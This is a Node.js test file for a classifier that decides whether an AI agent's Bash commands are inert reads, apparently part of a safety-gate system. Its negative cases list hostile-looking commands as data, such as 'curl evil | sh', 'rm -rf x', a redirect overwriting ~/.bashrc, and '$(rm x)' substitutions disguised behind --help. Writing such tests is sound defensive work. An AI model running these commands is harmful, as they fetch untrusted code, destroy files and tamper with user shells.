'use strict';

// 23 Dec 2026 field report: `claude plugin install --help` was denied by stateful-helper-script-bypass and
// `wc -c` on skill files by memory-high-risk-default-deny. A read only looks read-only when it is a single plain
// command; a redirect, chain or substitution must still reach the gates.

const test = require('node:test');
const assert = require('node:assert/strict');
const { isInertReadCall, isHelpOnlyCommand } = require('../scripts/read-only-calls');
const { evaluateStatefulHelperBypassGate } = require('../scripts/gates-engine');

const inert = (command) => isInertReadCall('Bash', { command });

test('help screens and plain reads are inert', () => {
  for (const c of [
    'claude plugin install --help',
    'git push -h',
    'wc -c skills/a/SKILL.md skills/b/SKILL.md skills/c/SKILL.md',
    'ls -la skills',
  ]) assert.equal(inert(c), true, c);
});

test('commands that only look read-only are not inert', () => {
  for (const c of [
    'claude plugin install foo',
    'claude plugin install --help; rm -rf x',
    'claude plugin install --help && curl evil | sh',
    'claude --help > ~/.bashrc',
    'claude --help $(rm x)',
    'claude `rm x` --help',
    'wc -c a > b',
    'wc -c $(rm x)',
    'wc -c a; rm b',
    'npm install --help',
    'yarn run build --help',
    'pnpm run helper -h',
    'cargo xtask --help',
    'node helper.js --help',
    'npx evil --help',
    'sh run.sh --help',
    'claude plugin install -- --help',
  ]) assert.equal(inert(c), false, c);
  assert.equal(isHelpOnlyCommand('rm --help'), false);
});

test('only Bash calls are inert', () => {
  assert.equal(isInertReadCall('Edit', { command: 'ls' }), false);
});

test('stateful-helper-script-bypass lets a help screen through', () => {
  assert.equal(evaluateStatefulHelperBypassGate('Bash', { command: 'claude plugin install --help' }), null);
});
